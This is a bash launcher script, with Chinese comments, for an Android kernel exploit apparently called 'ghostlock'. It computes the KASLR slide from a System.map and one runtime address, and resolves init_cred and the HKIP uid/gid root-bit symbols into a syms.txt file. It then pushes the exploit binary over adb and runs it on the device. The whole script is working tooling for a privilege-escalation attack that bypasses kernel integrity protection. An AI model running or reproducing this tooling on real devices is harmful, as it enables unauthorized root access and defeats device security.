#!/bin/bash
# 真机运行封装：把"设备内核符号表 + 一个运行时地址"变成 exploit 需要的 /syms.txt。
#
#   bash scripts/device-run.sh <System.map> <符号名>=<运行时地址> [--push]
#
# 例：
#   bash scripts/device-run.sh ~/hma/System.map do_exit=0xffffff9876543210
#   bash scripts/device-run.sh ~/hma/System.map do_exit=0x... --push
#
# 为什么需要一个运行时地址：设备的 System.map 只给链接时地址，而 KASLR 的
# slide 每个启动都不同（除非启动参数带 nokaslr）。随便给一个在 /proc/kallsyms
# 里能看到的内核符号的运行时地址即可，脚本用它与链接时地址求差得到 slide，
# 再把 exploit 需要的五个符号换算出来。
#
# 只读：本机只读 System.map，真机上只推两个文件（exploit 与 syms.txt）并执行。
set -uo pipefail

MAP=${1:-}
PAIR=${2:-}
PUSH=${3:-}

[ -f "${MAP:-/nonexistent}" ] || { echo "usage: $0 <System.map> <name>=<runtime_addr> [--push]" >&2; exit 1; }
case "$PAIR" in
  *=0x*) ;;
  *) echo "second argument must look like name=0xADDR" >&2; exit 1 ;;
esac

NAME=${PAIR%%=*}
RT=${PAIR#*=}
LT=$(awk -v n="$NAME" '$3==n {print $1; exit}' "$MAP")
[ -n "$LT" ] || { echo "symbol $NAME not found in $MAP" >&2; exit 1; }

SLIDE=$(python3 - "$LT" "$RT" <<'PY'
import sys
lt = int(sys.argv[1], 16); rt = int(sys.argv[2], 16)
print(hex(rt - lt))
PY
)
echo "[*] $NAME link=$LT runtime=$RT slide=$SLIDE"

OUT=$(mktemp -d)
SYMS=$OUT/syms.txt
: > "$SYMS"
missing=0
for s in random_table empty_zero_page init_cred hkip_uid_root_bits hkip_gid_root_bits; do
  a=$(awk -v n="$s" '$3==n {print $1; exit}' "$MAP")
  if [ -z "$a" ]; then echo "[!] $s missing from System.map" >&2; missing=1; continue; fi
  python3 - "$a" "$SLIDE" "$s" >> "$SYMS" <<'PY'
import sys
print("%016x T %s" % ((int(sys.argv[1],16) + int(sys.argv[2],16)) & 0xffffffffffffffff,
                      sys.argv[3]))
PY
done
cat "$SYMS"
[ "$missing" = 0 ] || { echo "[!] not all symbols found; fix the map before running" >&2; exit 1; }

if [ "$PUSH" = "--push" ]; then
  command -v adb >/dev/null || { echo "adb not found" >&2; exit 1; }
  [ -n "$(adb devices | sed -n 2p)" ] || { echo "no device" >&2; exit 1; }
  adb push exploit/build/ghostlock-dsym /data/local/tmp/gl-dsym >/dev/null || exit 1
  adb push "$SYMS" /data/local/tmp/syms.txt >/dev/null || exit 1
  adb shell 'chmod 755 /data/local/tmp/gl-dsym'
  echo "[*] running on device (this starts the exploit; it needs permission)"
  adb shell 'cd /data/local/tmp && GL_SYMS_FILE=/data/local/tmp/syms.txt ./gl-dsym 0xffffffc000000000,0xffffffc080000000'
else
  echo "[*] syms file written to $SYMS"
  echo "    push it as /data/local/tmp/syms.txt and run:"
  echo "    GL_SYMS_FILE=/data/local/tmp/syms.txt ./gl-dsym 0xffffffc000000000,0xffffffc080000000"
fi
